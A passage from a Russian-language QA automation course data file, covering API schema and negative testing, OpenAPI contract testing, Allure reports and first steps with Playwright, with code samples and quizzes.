                  code: 'import requests\nfrom jsonschema import validate\n\nUSER_SCHEMA = {\n    "type": "object",\n    "required": ["id", "name", "email"],\n    "properties": {\n        "id": {"type": "integer"},\n        "name": {"type": "string"},\n        "email": {"type": "string", "format": "email"},\n    },\n}\n\ndef test_user_schema():\n    r = requests.get("https://api.example.com/users/1")\n    assert r.status_code == 200\n    validate(r.json(), USER_SCHEMA)',
                },
                {
                  type: 'note',
                  text: 'Иногда схема пишется вручную, иногда генерируется из OpenAPI/Swagger. Второй вариант надёжнее: тест автоматически подхватит изменения контракта.',
                },
                {
                  type: 'p',
                  text: 'JSON Schema — это декларативный контракт: какие поля обязательны, какие типы допустимы, что делать с лишними ключами. По умолчанию `additionalProperties` не ограничен, поэтому API может добавить поле и тест этого не заметит. Если контракт строгий, укажите `additionalProperties: false` — тогда лишнее поле станет ошибкой, а не тихо проедет.',
                },
                {
                  type: 'code',
                  caption: 'Валидатор с форматами и всеми ошибками сразу',
                  lang: 'python',
                  code: 'from jsonschema import Draft202012Validator, FormatChecker\n\nvalidator = Draft202012Validator(USER_SCHEMA, format_checker=FormatChecker())\nerrors = list(validator.iter_errors(r.json()))\nassert not errors, \'; \'.join(f\'{list(e.path)}: {e.message}\' for e in errors)',
                },
                {
                  type: 'p',
                  text: '`jsonschema.validate` бросает исключение на первой ошибке — для отладки удобнее `iter_errors`, который вернёт все. Ключевое слово `format` (email, date-time, uri) по умолчанию не проверяется: нужен `FormatChecker`, иначе `format: email` — просто документация. Фиксируйте draft-версию (`Draft202012Validator`), иначе поведение зависит от библиотеки.',
                },
                {
                  type: 'table',
                  caption: 'Ключевые слова, которые реально ловят баги',
                  head: ['Ключевое слово', 'Что проверяет'],
                  rows: [
                    ['type', 'строка, число, объект, массив, boolean, null'],
                    ['required', 'список обязательных полей'],
                    ['properties', 'схема каждого поля'],
                    ['additionalProperties', 'запрет или схема лишних полей'],
                    ['items', 'схема элементов массива'],
                    ['enum / const', 'допустимый набор значений'],
                    ['pattern', 'регулярное выражение для строки'],
                    ['minimum / maximum', 'границы чисел'],
                    ['minItems / maxItems', 'длина массива'],
                  ],
                },
              ],
            },
            {
              id: 'qa-l20-s2',
              title: 'Негативные сценарии',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Позитивный сценарий — это треть работы. Настоящая ценность — в негативных: что API вернёт на некорректные данные, без токена, с истёкшей сессией, при слишком частых запросах.',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'Параметризованные негативные тесты',
                  code: 'import pytest, requests\n\n@pytest.mark.parametrize("headers, expected", [\n    ({}, 401),\n    ({"Authorization": "Bearer invalid"}, 401),\n    ({"Authorization": "Bearer expired"}, 401),\n    ({"Authorization": "Bearer valid"}, 200),\n])\ndef test_auth_required(headers, expected):\n    r = requests.get("https://api.example.com/me", headers=headers)\n    assert r.status_code == expected\n\n@pytest.mark.parametrize("payload, expected", [\n    ({"name": ""}, 422),\n    ({"name": "a" * 300}, 422),\n    ({}, 422),\n    ({"name": "valid"}, 201),\n])\ndef test_create_validation(payload, expected):\n    r = requests.post("https://api.example.com/users", json=payload)\n    assert r.status_code == expected',
                },
                {
                  type: 'p',
                  text: 'Негативные тесты удобно проектировать таблицей «вход → ожидаемый статус → что проверяем в теле». Так видно пробелы: если в матрице только 400 и 401, а 403, 409 и 429 не покрыты, тест-сьют выглядит зелёным, но не проверяет разграничение доступа, конфликты и лимиты.',
                },
                {
                  type: 'table',
                  caption: 'Матрица статусов',
                  head: ['Код', 'Когда', 'Что проверить в теле'],
                  rows: [
                    ['400', 'битый JSON, неверный тип поля', 'code/message, без stack trace'],
                    ['401', 'нет токена или он истёк', 'WWW-Authenticate, единый формат ошибки'],
                    ['403', 'токен валиден, прав нет', 'не раскрывает существование объекта'],
                    ['404', 'объект не найден', 'отличается от 403 по смыслу'],
                    ['409', 'конфликт: дубль email, версия', 'какое поле конфликтует'],
                    ['422', 'семантическая валидация', 'список полей с ошибками'],
                    ['429', 'превышен rate limit', 'Retry-After, лимит в заголовках'],
                    ['500', 'внутренняя ошибка', 'нет утечки деталей реализации'],
                  ],
                },
                {
                  type: 'p',
                  text: 'Проверяйте границы, а не только «пусто/не пусто»: строка ровно максимальной длины проходит, на символ больше — нет; число на нижней границе включительно; пустой массив vs отсутствующее поле. Для ошибок фиксируйте контракт тела (`code`, `message`, `details[].field`) — фронтенд завязывается на него так же, как на успешный ответ.',
                },
                {
                  type: 'code',
                  caption: 'Единый ассерт на формат ошибки',
                  lang: 'python',
                  code: 'def assert_error(r, status, code):\n    assert r.status_code == status, r.text\n    body = r.json()\n    assert body[\'code\'] == code\n    assert isinstance(body[\'message\'], str) and body[\'message\']\n    assert \'traceback\' not in r.text.lower()',
                },
              ],
            },
            {
              id: 'qa-l20-s3',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Что важнее всего проверять в API-тесте помимо статус-кода?',
                options: [
                  { id: 'a', text: 'Время ответа' },
                  { id: 'b', text: 'Схему ответа: обязательные поля и их типы' },
                  { id: 'c', text: 'Размер ответа в байтах' },
                  { id: 'd', text: 'IP-адрес сервера' },
                ],
                correct: ['b'],
                explanation:
                  'Схема — это контракт. Если поле переименовали или изменили тип, клиенты сломаются, даже если статус-код 200. Валидация схемы ловит такие изменения раньше.',
              },
            },
            {
              id: 'qa-l20-s4',
              title: 'Схемы из OpenAPI: contract testing',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Писать схемы руками — долго и легко разойтись с реальностью. Если у API есть OpenAPI/Swagger-спецификация, схему можно взять оттуда и валидировать ответы автоматически. Это и есть contract testing: тест проверяет соответствие API его же контракту.',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'Валидация ответа по OpenAPI-спецификации',
                  code: 'import requests, yaml\nfrom openapi_core import OpenAPIRequestValidator\nfrom openapi_core.contrib.requests import RequestsOpenAPIRequest\n\nspec = yaml.safe_load(open("openapi.yaml"))\nvalidator = OpenAPIRequestValidator(spec)\n\ndef test_matches_openapi():\n    r = requests.get("https://api.example.com/users/1")\n    request = RequestsOpenAPIRequest(r.request)\n    response = validator.validate_response(request, r)\n    # если схема ответа не совпала с OpenAPI — исключение',
                },
                {
                  type: 'list',
                  items: [
                    'OpenAPI / Swagger — стандарт описания REST API (YAML или JSON)',
                    'Валидация по спецификации = contract testing',
                    'Ловит расхождения между документацией и реальным поведением',
                    'Инструменты: openapi-core (Python), schemathesis, Dredd',
                    'Схема — единый источник правды: клиенты генерят код из неё, тесты — валидируют по ней',
                  ],
                },
                {
                  type: 'note',
                  text: 'Если у команды нет OpenAPI-спеки — это первый кандидат на введение. Без неё «валидация схемы» быстро расходится с реальностью: кто-то добавил поле — тест зелёный, документация старая, клиенты падают.',
                },
                {
                  type: 'p',
                  text: 'OpenAPI-спека — это дерево: `paths` описывают эндпоинты, `components/schemas` — переиспользуемые модели, `$ref` ссылается на них. Валидация по спеке проверяет не только тело ответа, но и статус, content-type и обязательные заголовки. Поэтому контрактный тест ловит расхождение «документация обещает одно, сервис отдаёт другое».',
                },
                {
                  type: 'code',
                  caption: 'Валидация ответа по спецификации (openapi-core)',
                  lang: 'python',
                  code: 'import requests\nfrom openapi_core import OpenAPI\nfrom openapi_core.contrib.requests import RequestsOpenAPIRequest, RequestsOpenAPIResponse\n\nspec = OpenAPI.from_file_path(\'openapi.yaml\')\n\ndef test_user_contract():\n    r = requests.get(\'https://api.example.com/users/1\')\n    result = spec.validate_response(\n        RequestsOpenAPIRequest(r.request),\n        RequestsOpenAPIResponse(r),\n    )\n    assert result.errors == []',
                },
                {
                  type: 'p',
                  text: 'Перед прогоном тестов саму спеку стоит проверить линтером: `openapi-spec-validator`, Redocly CLI или Vacuum. Битая спека даёт ложные падения на ровном месте. Полезно также проверять, что каждый эндпоинт покрыт хотя бы одним тестом: `schemathesis` умеет прогонять всю спеку целиком.',
                },
                {
                  type: 'list',
                  items: [
                    'openapi-core — валидирует запрос и ответ в рантайме по спеке',
                    'schemathesis — генерирует запросы и проверяет соответствие схеме, умеет фаззинг',
                    'openapi-spec-validator / Redocly / Vacuum — линт самой спецификации',
                    'Dredd — исторический инструмент, сегодня чаще заменяется Schemathesis',
                    'спеку храните в репозитории рядом с тестами и версионируйте вместе с кодом',
                  ],
                },
              ],
            },
            {
              id: 'qa-l20-s5',
              title: 'Проверь себя: что проверять',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте проверку API и то, что она ловит',
                pairs: [
                  { left: 'HTTP-статус', right: 'Успех/ошибка (200, 401, 404, 500)' },
                  { left: 'Схема ответа (jsonschema)', right: 'Переименование поля, неверный тип' },
                  { left: 'Негативные сценарии', right: 'Пустые поля, огромные строки, отсутствие токена' },
                  { left: 'OpenAPI contract testing', right: 'Расхождение API с документацией' },
                ],
                explanation:
                  'Статус — успех/ошибка. Схема — типы и обязательные поля. Негатив — поведение на «плохих» данных. OpenAPI — соответствие документации. Вместе — четыре уровня проверки контракта API, которые покрывают 90% регрессий.',
              },
            },
          ],
        },
        {
          id: 'qa-l20b',
          title: 'Allure Report: шаги, вложения и аналитика в CI',
          minutes: 25,
          steps: [
            {
              id: 'qa-l20b-s1',
              title: 'Зачем нужен Allure Report в автотестах',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Консольный вывод `pytest` удобен разработчику, но менеджеру, ручному тестировщику или лиду нужен наглядный интерактивный отчёт: какие бизнес-сценарии упали, на каком именно шаге произошёл сбой, как выглядит скриншот экрана и какие HTTP-запросы уходили в момент ошибки. **Allure Report** — индустриальный стандарт отчётности в Python/Java/TS.',
                },
                {
                  type: 'mermaid',
                  caption: 'Жизненный цикл отчёта Allure в CI',
                  code: 'graph LR\n  Pytest["pytest --alluredir=allure-results"] --> JSON["Сырые JSON/XML +<br/>скриншоты (.png)"]\n  JSON --> CLI["allure generate /<br/>allure serve"]\n  CLI --> HTML["Интерактивный HTML-отчёт<br/>(графики, шаги, история)"]',
                },
                {
                  type: 'code',
                  lang: 'bash',
                  caption: 'Установка и генерация отчёта',
                  code: 'pip install allure-pytest\n\n# 1. Прогон тестов с сохранением сырых результатов\npytest --alluredir=allure-results\n\n# 2. Открыть интерактивный отчёт в браузере (требует установленный Allure CLI)\nallure serve allure-results',
                },
                {
                  type: 'p',
                  text: 'Allure разделяет прогон и отчёт: `allure-pytest` во время тестов пишет в `allure-results` сырые JSON-файлы и вложения, а `allure generate` собирает из них статический HTML. Поэтому в CI результаты — это артефакт, который можно скачать и открыть даже без сервера; для истории и трендов каталог `history/` переносят из предыдущего отчёта.',
                },
                {
                  type: 'table',
                  caption: 'Что лежит в allure-results',
                  head: ['Файл', 'Назначение'],
                  rows: [
                    ['*-result.json', 'один тест: статус, шаги, вложения, метки'],
                    ['*-container.json', 'группировка шагов и фикстур (before/after)'],
                    ['*-attachment.*', 'скриншоты, логи, JSON, HAR'],
                    ['environment.properties', 'окружение: стенд, браузер, версия'],
                    ['categories.json', 'правила классификации дефектов'],
                    ['executor.json', 'кто и где запускал (CI-система)'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Генерация и публикация в CI',
                  lang: 'bash',
                  code: 'pytest --alluredir=allure-results --clean-alluredir\nallure generate allure-results -o allure-report --clean\n\n# history: сохранить тренды между прогонами\ncp -r allure-report/history allure-results/history\n\n# публикация статики, например на GitHub Pages\n# actions/upload-pages-artifact -> actions/deploy-pages',
                },
                {
                  type: 'p',
                  text: '`environment.properties` и `executor.json` превращают отчёт из «списка тестов» в инструмент разбора: видно, на каком стенде и в каком браузере упало. Категории (`categories.json`) автоматически раскладывают падения на «продуктовый баг», «тест нестабилен», «окружение» — это экономит часы на триаже в большом прогоне.',
                },
              ],
            },
            {
              id: 'qa-l20b-s2',
              title: 'Декораторы @allure.step, @allure.title и attach скриншотов',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Чтобы отчёт читался как сценарий, методы Page Object и API-клиента оборачивают в `@allure.step`, а при падении UI-теста в хуке `pytest_runtest_makereport` прикрепляют скриншот и HTML-исходник страницы через `allure.attach`.',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'Оформление теста и Page Object с Allure',
                  code: 'import allure\nfrom allure_commons.types import AttachmentType\n\nclass LoginPage:\n    def __init__(self, page):\n        self.page = page\n\n    @allure.step("Открыть страницу логина")\n    def open(self):\n        self.page.goto("/login")\n        return self\n\n    @allure.step("Войти под пользователем {email}")\n    def login(self, email: str, password: str):\n        self.page.get_by_label("Email").fill(email)\n        self.page.get_by_label("Password").fill(password)\n        self.page.get_by_role("button", name="Войти").click()\n        return self\n\n@allure.epic("Авторизация")\n@allure.feature("Вход по паролю")\n@allure.severity(allure.severity_level.BLOCKER)\n@allure.title("Успешный вход зарегистрированного пользователя")\ndef test_login_success(page):\n    LoginPage(page).open().login("anna@example.com", "secret")\n    with allure.step("Проверить переход в личный кабинет"):\n        assert "/dashboard" in page.url',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'Хук в conftest.py: автоматический скриншот при падении теста',
                  code: 'import pytest\nimport allure\n\n@pytest.hookimpl(tryfirst=True, hookwrapper=True)\ndef pytest_runtest_makereport(item, call):\n    outcome = yield\n    rep = outcome.get_result()\n    if rep.when == "call" and rep.failed:\n        page = item.funcargs.get("page")\n        if page:\n            allure.attach(\n                page.screenshot(full_page=True),\n                name="screenshot_on_failure",\n                attachment_type=allure.attachment_type.PNG,\n            )',
                },
                {
                  type: 'p',
                  text: 'Статические декораторы задают метки на уровне функции, а `allure.dynamic.*` позволяют менять их во время теста — критично для параметризованных кейсов, где заголовок должен содержать параметры. Динамические вызовы делайте в начале теста: значения, выставленные после падения, в отчёт не попадут.',
                },
                {
                  type: 'code',
                  caption: 'Динамические метки, вложения и вложенные шаги',
                  lang: 'python',
                  code: 'import allure\n\n@allure.title(\'Оформление заказа: {qty} шт.\')\n@pytest.mark.parametrize(\'qty\', [1, 5])\ndef test_order(qty):\n    allure.dynamic.severity(allure.severity_level.CRITICAL)\n    allure.dynamic.tag(\'checkout\', \'smoke\')\n    allure.dynamic.link(\'https://jira.example.com/browse/QA-12\', name=\'QA-12\')\n\n    with allure.step(f\'Создать заказ на {qty} единиц\'):\n        order = api.create_order(qty)\n        allure.attach(str(order), \'order.json\', allure.attachment_type.JSON)',
                },
                {
                  type: 'p',
                  text: '`@allure.step(\'Войти как {email}\')` подставляет аргументы функции в название шага — не пишите их вручную в строке. Вложенность шагов отражает сценарий: тест → шаг Page Object → подшаг. Слишком мелкие шаги (каждый клик) делают отчёт нечитаемым, слишком крупные — скрывают место падения.',
                },
                {
                  type: 'list',
                  items: [
                    'attach() принимает bytes, str или файл; тип задаётся allure.attachment_type',
                    'ссылки: allure.link, allure.issue, allure.testcase — ведут в Jira/TMS',
                    'метки: epic, feature, story, severity, owner, tag',
                    'allure.description и description_html — для подробного контекста теста',
                    'не прикрепляйте гигабайты: скриншот + trace.zip достаточно для разбора',
                  ],
                },
              ],
            },
            {
              id: 'qa-l20b-s3',
              title: 'Проверь себя: Allure-декораторы',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте декоратор или функцию Allure и её назначение',
                pairs: [
                  { left: '@allure.step("...")', right: 'Разбить метод или действие на вложенный читаемый шаг в отчёте' },
                  { left: 'allure.attach(..., AttachmentType.PNG)', right: 'Прикрепить скриншот браузера или лог-файл к упавшему тесту' },
                  { left: '@allure.severity(...)', right: 'Указать критичность теста (BLOCKER, CRITICAL, NORMAL, MINOR)' },
                  { left: '--alluredir=allure-results', right: 'Флаг pytest для сохранения сырых файлов результатов' },
                ],
                explanation:
                  '@allure.step структурирует действия, allure.attach прикрепляет артефакты (скриншоты, JSON, логи), @allure.severity задаёт важность, а --alluredir указывает папку для сбора результатов.',
              },
            },
            {
              id: 'qa-l20b-s4',
              title: 'Проверь себя: этапы работы с отчётом',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Что именно создаёт команда `pytest --alluredir=allure-results`?',
                options: [
                  { id: 'a', text: 'Готовый единый index.html файл с графиками' },
                  { id: 'b', text: 'Набор сырых JSON-файлов и вложений, из которых затем генерируется HTML-отчёт через Allure CLI' },
                  { id: 'c', text: 'PDF-документ для отправки по почте' },
                  { id: 'd', text: 'Docker-контейнер с веб-сервером' },
                ],
                correct: ['b'],
                explanation:
                  'Плагин allure-pytest во время прогона пишет только сырые JSON-результаты и бинарные вложения (скриншоты/логи). Финальный интерактивный HTML-отчёт собирается командой `allure generate` или `allure serve`.',
              },
            },
            {
              id: 'qa-l20b-s5',
              title: 'Проверь себя: вложения при падении',
              type: 'quiz',
              quiz: {
                kind: 'multiple',
                question: 'Какие артефакты полезно автоматически прикреплять через `allure.attach` при падении E2E-теста?',
                options: [
                  { id: 'a', text: 'Скриншот страницы в момент падения (PNG)' },
                  { id: 'b', text: 'Исходный код страницы (page.content()) и логи консоли браузера' },
                  { id: 'c', text: 'Весь каталог node_modules проекта' },
                  { id: 'd', text: 'Trace-архив Playwright или сетевые запросы (HAR)' },
                ],
                correct: ['a', 'b', 'd'],
                explanation:
                  'Скриншот, DOM-снимок, консольные ошибки и trace/HAR позволяют разработчику воспроизвести и починить падение без локального перезапуска теста.',
              },
            },
          ],
        },
      ],
    },

    // ─────────────────────────────────────────────
    // m2 — Playwright базово (было qa-m7)
    // ─────────────────────────────────────────────
    {
      id: 'qa-a-m2',
      title: 'UI-автоматизация: Playwright',
      lessons: [
        {
          id: 'qa-l21',
          title: 'Зачем UI-тесты и какой инструмент выбрать',
          minutes: 20,
          steps: [
            {
              id: 'qa-l21-s1',
              title: 'Где UI-тесты в пирамиде',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'UI-тесты (они же E2E, end-to-end) проходят через весь стек — от клика в браузере до записи в БД. Это самый «честный» тип тестов: если он зелёный, пользователь действительно сможет пройти сценарий. Но и самый дорогой: медленный, хрупкий, требует поднятого окружения.',
                },
                {
                  type: 'p',
                  text: 'Поэтому в пирамиде их мало — только критичные пути: логин, оплата, ключевые бизнес-сценарии. Проверять UI-тестами, что «кнопка красная» — плохая идея: это дешевле сделать скриншотным или юнит-тестом.',
                },
                {
                  type: 'table',
                  caption: 'Когда UI-тест оправдан',
                  head: ['Сценарий', 'Стоит ли автоматизировать'],
                  rows: [
                    ['Логин / регистрация', 'Да, критичный путь'],
                    ['Оформление заказа', 'Да, деньги'],
                    ['Восстановление пароля', 'Да, регулярный сценарий'],
                    ['Проверка цвета кнопки', 'Нет — это unit или visual-тест'],
                    ['Форма с 20 полями', 'Частично — API-тесты дешевле'],
                  ],
                },
                {
                  type: 'note',
                  text: 'Правило: если сценарий можно проверить через API — проверяйте через API. UI-тест нужен там, где важна именно связка «браузер + фронтенд + бэкенд».',
                },
                {
                  type: 'p',
                  text: 'Пирамида — про распределение затрат, а не про запрет E2E. Юнит-тесты быстрые и точные, но не видят интеграции; API-тесты проверяют контракты и бизнес-правила без браузера; E2E проходят весь стек, но стоят секунды на кейс и требуют окружения. Чем выше уровень, тем дороже поддержка и тем выше флаки.',
                },
                {
                  type: 'mermaid',
                  caption: 'Пропорции, а не абсолютные числа',
                  code: 'graph TD\n  E2E[E2E 5-10 процентов критичные пути] --> API[API 20-30 процентов контракты и правила]\n  API --> UNIT[Unit 60-70 процентов логика и границы]\n  E2E --> COST[Дорого медленно и флаки]\n  UNIT --> FAST[Дёшево быстро и стабильно]',
                },
                {
                  type: 'table',
                  caption: 'Сравнение уровней',
                  head: ['Уровень', 'Скорость', 'Что ловит', 'Чего не видит'],
                  rows: [
                    ['unit', 'миллисекунды', 'логику, границы, исключения', 'интеграцию и UI'],
                    ['API', 'десятки мс', 'контракты, права, валидацию', 'вёрстку и JS'],
                    ['E2E', 'секунды-минуты', 'сквозной сценарий в браузере', 'причину бага без trace'],
                    ['visual', 'секунды', 'регрессии вёрстки', 'функциональность'],
                  ],
                },
                {
                  type: 'p',
                  text: '«Тестовый трофей» переносит акцент на интеграционные и API-тесты — это разумно для микросервисов, где юнит-тестов много, а стыков мало. Но принцип тот же: E2E держим на критичных путях, а не на каждом поле формы. Бюджет флаки: если E2E-тест падает без причины чаще, чем раз в 50 прогонов, его чинят или удаляют. Полезная метрика — доля флаков в E2E за спринт: если падения без изменения кода превышают треть, набор нужно стабилизировать, а не расширять.',
                },
              ],
            },
            {
              id: 'qa-l21-s2',
              title: 'Selenium, Playwright, Cypress',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Три главных инструмента UI-автоматизации. Выбор зависит от языка команды и типа приложения.',
                },
                {
                  type: 'table',
                  caption: 'Сравнение',
                  head: ['Инструмент', 'Языки', 'Сильная сторона', 'Слабость'],
                  rows: [
                    ['Selenium', 'Python, Java, JS, C#', 'Стандарт индустрии, огромное сообщество', 'Медленный, требует WebDriver, нет auto-waiting'],
                    ['Playwright', 'Python, JS/TS, Java, .NET', 'Быстрый, auto-waiting, trace viewer, несколько браузеров из коробки', 'Моложе, меньше русскоязычных материалов'],
                    ['Cypress', 'JavaScript / TypeScript', 'Отличный DX, быстрая отладка', 'Только JS, ограничен работой в одном табе, слабее на сложных сценариях'],
                  ],
                },
                {
                  type: 'p',
                  text: 'Для Python-команды в 2025 году Playwright — оптимальный выбор. Он обходит Selenium по скорости и надёжности, а Cypress отпадает из-за JS-only. Selenium имеет смысл, если в команде уже есть большая база тестов на нём — переписывать всё ради «модности» не стоит.',
                },
                {
                  type: 'note',
                  text: 'Playwright от Microsoft, Selenium — от сообщества (изначально ThoughtWorks), Cypress — коммерческий продукт с открытым ядром. Все три бесплатны для базового использования.',
                },
                {
                  type: 'p',
                  text: 'Разница в архитектуре объясняет поведение инструментов. Selenium управляет браузером по W3C WebDriver: каждый шаг — HTTP-команда к драйверу, поэтому возможны гонки и нужны явные ожидания. Playwright держит постоянное соединение с браузером (CDP для Chromium, собственные протоколы для Firefox/WebKit) и знает о состоянии страницы больше, отсюда auto-waiting и трассировка.',
                },
                {
                  type: 'table',
                  caption: 'Архитектурные отличия',
                  head: ['Критерий', 'Selenium', 'Playwright', 'Cypress'],
                  rows: [
                    ['Протокол', 'W3C WebDriver', 'CDP/собственный', 'работает внутри браузера'],
                    ['Ожидания', 'явные wait_*', 'auto-waiting + expect', 'retry-able команды'],
                    ['Вкладки/окна', 'полноценно', 'полноценно', 'ограничено'],
                    ['iframe', 'switch_to', 'frame_locator', 'через плагин'],
                    ['Параллель', 'Grid/Selenium 4', 'context\'ы + xdist', 'платный Dashboard'],
                    ['Языки', 'все популярные', 'Python/JS/Java/.NET', 'только JS/TS'],
                  ],
                },
                {
                  type: 'p',
                  text: 'Cypress исполняет тест в том же браузерном процессе и управляет приложением через DOM, а не внешним протоколом. Это даёт отличный DX и мгновенный hot-reload, но ограничивает работу с несколькими вкладками, кросс-доменными сценариями и мобильными браузерами. Playwright управляет браузером снаружи, поэтому этих ограничений нет.',
                },
                {
                  type: 'p',
                  text: 'Выбор в 2025 для Python-команды: Playwright по умолчанию; Selenium — если уже есть большая база тестов и Grid-инфраструктура; Cypress — если продукт и команда целиком на JS и нужен компонентный testing. Переписывать работающий набор только ради модности — почти всегда минус.',
                },
              ],
            },
            {
              id: 'qa-l21-s3',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'multiple',
                question: 'Какие сценарии оправдано покрывать UI-тестами, а не API-тестами?',
                options: [
                  { id: 'a', text: 'Логин пользователя через форму' },
                  { id: 'b', text: 'Проверка, что API возвращает 404 на несуществующий ID' },
                  { id: 'c', text: 'Оформление заказа: корзина → оплата → подтверждение' },
                  { id: 'd', text: 'Проверка цвета кнопки «Купить»' },
                ],
                correct: ['a', 'c'],
                explanation:
                  'UI-тесты оправданы там, где важна связка «браузер + фронтенд + бэкенд». Проверка 404 — API-тест (быстрее, стабильнее). Цвет кнопки — unit или visual-regression, не E2E.',
              },
            },
            {
              id: 'qa-l21-s4',
              title: 'Когда UI-тесты НЕ нужны: антипаттерны',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'UI-тесты — самые дорогие в поддержке. Пять сценариев, где их использование превращает набор в «вечно красный CI», и что делать вместо.',
                },
                {
                  type: 'list',
                  items: [
                    'Проверка вёрстки и цветов — визуальные тесты (Playwright screenshot) или unit-тесты CSS, не E2E-клики',
                    'Дублирование API-тестов — если сценарий проверяется запросом, не надо «кликать по форме» на 100 тестов',
                    'Массовые проверки валидации (пустые поля, длина) — параметризованные API-тесты в разы быстрее',
                    'Тестирование производительности через UI — для этого нагрузочные тесты (Locust, k6), UI даст неверные цифры',
                    'Проверка «каждой страницы на каждом устройстве» — матрица взрывается: 5 страниц × 20 устройств = 100 медленных тестов',
                  ],
                },
                {
                  type: 'note',
                  text: 'Правило: если сценарий можно проверить «ниже» (API, unit, визуальный тест) — проверяйте ниже. UI-тест оставьте только на то, что действительно требует браузера: навигация, JavaScript-логика, интеграция фронта с бэком.',
                },
                {
                  type: 'p',
                  text: 'Антипаттерн «мороженое» (ice-cream cone) — когда E2E-тестов больше, чем юнит-тестов: набор растёт, прогон занимает часы, падения не локализуются. Исправление не в том, чтобы удалить E2E, а в том, чтобы перенести проверки на уровень ниже и оставить в браузере только то, что требует браузера.',
                },
                {
                  type: 'list',
                  items: [
                    'логин через UI в каждом тесте — сделайте API-логин и storage_state',
                    'подготовка данных кликами — создавайте данные через API или фикстуры БД',
                    'time.sleep и «подождать 5 секунд» — ждите конкретного состояния через expect',
                    'селекторы вида div:nth-child(3) — переходите на get_by_role и data-testid',
                    'один общий аккаунт на все тесты — генерируйте уникального пользователя на тест',
                    'проверка валидации 20 полей через UI — параметризуйте API-тесты',
                    'тесты сторонних виджетов и капчи — мокайте их или исключайте из E2E',
                  ],
                },
                {
                  type: 'table',
                  caption: 'Антипаттерн и замена',
                  head: ['Антипаттерн', 'Чем заменить'],
                  rows: [
                    ['UI-логин в каждом тесте', 'API-логин + storage_state'],
                    ['UI-создание данных', 'API-фабрика или фикстура БД'],
                    ['фиксированные паузы', 'expect с auto-waiting'],
                    ['CSS/XPath-селекторы', 'роли и data-testid'],
                    ['общий стейт между тестами', 'уникальные данные на тест'],
                  ],
                },
                {
                  type: 'p',
                  text: 'Считайте стоимость: 100 E2E-тестов по 8 секунд — это 13 минут последовательно, плюс минуты на подготовку окружения, плюс разбор флаков. Те же проверки на API-уровне — секунды. E2E оправдан там, где проверяется именно связка браузера и бэкенда: навигация, JS-логика, интеграция форм, авторизация через реальный UI.',
                },
              ],
            },
            {
              id: 'qa-l21-s5',
              title: 'Проверь себя: инструменты',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте инструмент и его ключевую особенность',
                pairs: [
                  { left: 'Selenium', right: 'Стандарт индустрии, WebDriver, любой язык' },
                  { left: 'Playwright', right: 'Auto-waiting, trace viewer, несколько браузеров' },
                  { left: 'Cypress', right: 'JS-only, отличный DX в браузере' },
                  { left: 'Визуальные тесты', right: 'Скриншот-сравнение, а не клики' },
                ],
                explanation:
                  'Selenium — универсальность, но медленный. Playwright — скорость и надёжность (стандарт 2025 для Python). Cypress — JS-команды с хорошим DX. Визуальные тесты — отдельный инструмент для проверки вёрстки, не заменяет E2E.',
              },
            },
          ],
        },
        {
          id: 'qa-l22',
          title: 'Playwright: первые шаги',
          minutes: 25,
          steps: [
            {
              id: 'qa-l22-s1',
              title: 'Установка и первый тест',
              type: 'theory',
              blocks: [
                {
                  type: 'code',
                  lang: 'bash',
                  caption: 'Установка',
                  code: 'pip install pytest-playwright\nplaywright install chromium\n\n# для других браузеров:\nplaywright install firefox webkit',
                },
                {
                  type: 'p',
                  text: 'Плагин pytest-playwright даёт фикстуры page, browser, context и умеет всё, что нужно для старта. Отдельно ставить pytest не надо — он уже стоит, если вы прошли модуль qa-a-m1.',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'Первый тест: проверяем заголовок',
                  code: 'from playwright.sync_api import Page, expect\n\ndef test_homepage_title(page: Page):\n    page.goto("https://example.com")\n    expect(page).to_have_title("Example Domain")\n    expect(page.get_by_role("heading", name="Example Domain")).to_be_visible()',
                },
                {
                  type: 'list',
                  items: [
                    'page.goto(url) — перейти по адресу',
                    'page.get_by_role(...) — найти элемент по ARIA-роли (лучший способ)',
                    'expect(...) — проверка с auto-waiting: если элемент появится через 2 сек, expect дождётся',
                    'sync_api используется для обычных тестов, async_api — для async-кода',
                  ],
                },
                {
                  type: 'note',
                  text: 'В Playwright почти всегда используют expect(...), а не assert. Причина: expect умеет ждать. Если элемент ещё не отрисовался — expect перепроверит через 100 мс, ещё раз, ещё, пока не истечёт таймаут (по умолчанию 5 сек).',
                },
                {
                  type: 'p',
                  text: '`pytest-playwright` даёт не только фикстуру `page`, но и параметры командной строки, которые переопределяют запуск без правки кода. Это удобно для отладки: один и тот же тест можно прогнать headless в CI и в видимом браузере локально, не меняя ни строки.',
                },
                {
                  type: 'code',
                  caption: 'Отладка через CLI вместо правок кода',
                  lang: 'bash',
                  code: 'pytest --headed                      # показать браузер\npytest --browser firefox             # другой движок\npytest --browser chromium --browser webkit  # матрица\npytest --device=\'iPhone 13\'          # эмуляция устройства\npytest --slowmo=500                  # замедлить действия\npytest --viewport=1920x1080          # размер окна\npytest -k test_login --headed --slowmo=300',
                },
                {
                  type: 'table',
                  caption: 'Фикстуры pytest-playwright',
                  head: ['Фикстура', 'Что даёт'],
                  rows: [
                    ['playwright', 'точка входа, запуск браузеров'],
                    ['browser_type', 'движок: chromium, firefox, webkit'],
                    ['browser', 'запущенный браузер (session)'],
                    ['context', 'изолированный контекст: куки, кэш, storage'],
                    ['page', 'вкладка внутри context (function)'],
                  ],
                },
                {
                  type: 'p',
